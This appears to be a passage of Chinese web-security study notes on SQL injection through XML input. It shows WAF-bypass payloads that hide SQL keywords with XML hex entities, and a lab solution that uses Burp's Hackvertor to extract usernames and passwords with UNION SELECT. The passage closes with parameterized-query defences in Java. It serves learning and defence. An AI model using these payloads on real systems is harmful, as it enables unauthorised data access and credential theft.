SELECT * FROM information_schema.tables
```

## 不同情境下的 SQL 注入

在之前的实验中，你通过查询字符串注入了恶意 SQL 负载。不过，凡是应用程序会当作 SQL 查询处理的、你可控制的输入，都可以用来执行 SQL 注入攻击。例如，有些网站会接收 JSON 或 XML 格式的输入，并用这些输入查询数据库。

不同的格式可能提供不同的混淆手段，使原本会被 WAF 和其他防御机制拦截的攻击得以通过。较弱的实现通常只在请求中查找常见的 SQL 注入关键字，因此你可以通过编码或转义被禁用的关键字来绕过这些过滤器。例如，下面这个基于 XML 的 SQL 注入就是用 XML 转义序列来编码字符：

```xml
<stockCheck>
    <productId>123</productId>
    <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```

这些内容会在服务器端完成解码，然后再传给 SQL 解释器。

## 例 16：通过XML编码实现过滤环绕的SQL注入

请求参数是 XML 格式的 SQL 注入，而且 WAF 会拦截明文关键字。因为 XML 解析器会把 `&#x53;` 这类数字字符引用还原成 S，所以十六进制或十进制编码能绕过过滤器。

用bp的 Hackvertor 插件

```text
<@hex_entities>1 UNION SELECT username || '~' || password FROM users -- </@hex_entities>
```

![2026_12_23_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_1.png)

## 如何防止 SQL 注入

你可以在查询中使用参数化查询而不是在查询内拼接，从而防止大多数 SQL 注入实例。这些参数化查询也被称为“预备语句”。

以下代码易受SQL注入攻击，因为用户输入直接被拼接到查询中：

```java
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```

您可以以一种方式重写此代码，以防止用户输入干扰查询结构：

```java
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

你可以在任何情况下使用带参数的查询，比如查询中出现不可信任输入作为数据的情况，包括 WHERE 子句，以及 INSERT 或 UPDATE 语句中的值。它们不能用于处理查询其他部分的不受信任输入，例如表或列名，或 ORDER BY 子句。将不受信任数据放入查询部分的应用功能需要采取不同的方法，例如：

- 将允许的输入值列入白名单。
- 使用不同的逻辑来实现所需的行为。

为了使参数化查询有效防止 SQL 注入，查询中使用的字符串必须始终是硬编码的常量。它绝不能包含任何来源的变量数据。不要被诱惑逐个案例判断某个数据项目是否可信，对于被认为安全的案例，请继续在查询中使用字符串拼接。很容易在数据的可能来源上犯错，或者对其他代码的更改会污染可信数据。
